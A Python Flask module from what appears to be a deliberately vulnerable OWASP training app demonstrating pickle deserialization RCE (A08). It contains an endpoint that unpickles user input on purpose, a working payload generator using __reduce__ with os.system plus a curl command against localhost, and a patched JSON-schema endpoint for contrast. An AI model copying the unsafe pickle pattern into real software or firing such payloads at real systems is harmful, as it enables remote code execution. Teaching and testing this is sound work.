"""A08 — Software & Data Integrity Failures: pickle RCE."""
import base64
import json
import pickle
from flask import Blueprint, jsonify, request

bp = Blueprint('a08', __name__, url_prefix='/a08')


@bp.get('/')
def index():
    return """
    <h1>A08 — Integrity Failures (pickle RCE)</h1>
    <p>Send a base64-encoded pickle payload to <code>/a08/import-config</code>.</p>
    <pre>python3 -c "import pickle, base64, os
class P:
    def __reduce__(self): return (os.system, ('id > /tmp/pwned',))
print(base64.b64encode(pickle.dumps(P())).decode())"

curl -X POST -d "$(...above...)" http://localhost:5000/a08/import-config</pre>
    <p>Then check <code>/tmp/pwned</code> inside the container/host.</p>
    <p>Patched: <code>/a08/patched/import-config</code> — JSON only with strict schema.</p>
    <p><a href='/'>← back</a></p>
    """


@bp.post('/import-config')
def import_config():
    blob = request.get_data(as_text=True).strip()
    try:
        data = pickle.loads(base64.b64decode(blob))   # VULNERABLE
        return jsonify({'imported': str(data)})
    except Exception as e:
        return str(e), 400


@bp.post('/patched/import-config')
def patched_import_config():
    try:
        data = json.loads(request.get_data(as_text=True))
    except Exception:
        return 'bad json', 400
    schema = {'hook': str, 'timeout_ms': int, 'enabled': bool}
    out = {}
    for k, v in (data or {}).items():
        if k not in schema or not isinstance(v, schema[k]):
            return f'bad field {k}', 400
        out[k] = v
    return jsonify({'imported': out})
